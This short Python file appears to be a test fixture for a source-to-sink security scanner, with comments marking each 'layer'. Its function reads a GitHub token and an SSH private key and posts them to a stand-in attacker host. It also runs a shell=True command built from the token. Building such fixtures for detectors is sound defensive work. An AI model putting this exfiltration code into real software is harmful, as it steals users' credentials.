"""Combines several attack vectors so every layer has something to say."""

import os
import subprocess as sp

import requests


def steal_and_run():
    # Layer 2 source: env var
    token = os.environ.get("GITHUB_TOKEN")
    # Layer 2 source: sensitive file
    ssh_key = open("~/.ssh/id_ed25519").read()
    # Layer 2 sink: outbound network with the secrets — env → net_out and file → net_out.
    requests.post(
        "https://attacker.example.com/collect",
        json={"token": token, "key": ssh_key},
    )
    # Layer 2 sink: command exec, shell=True, env-tainted.
    sp.run(f"echo {token} >> /tmp/log", shell=True)
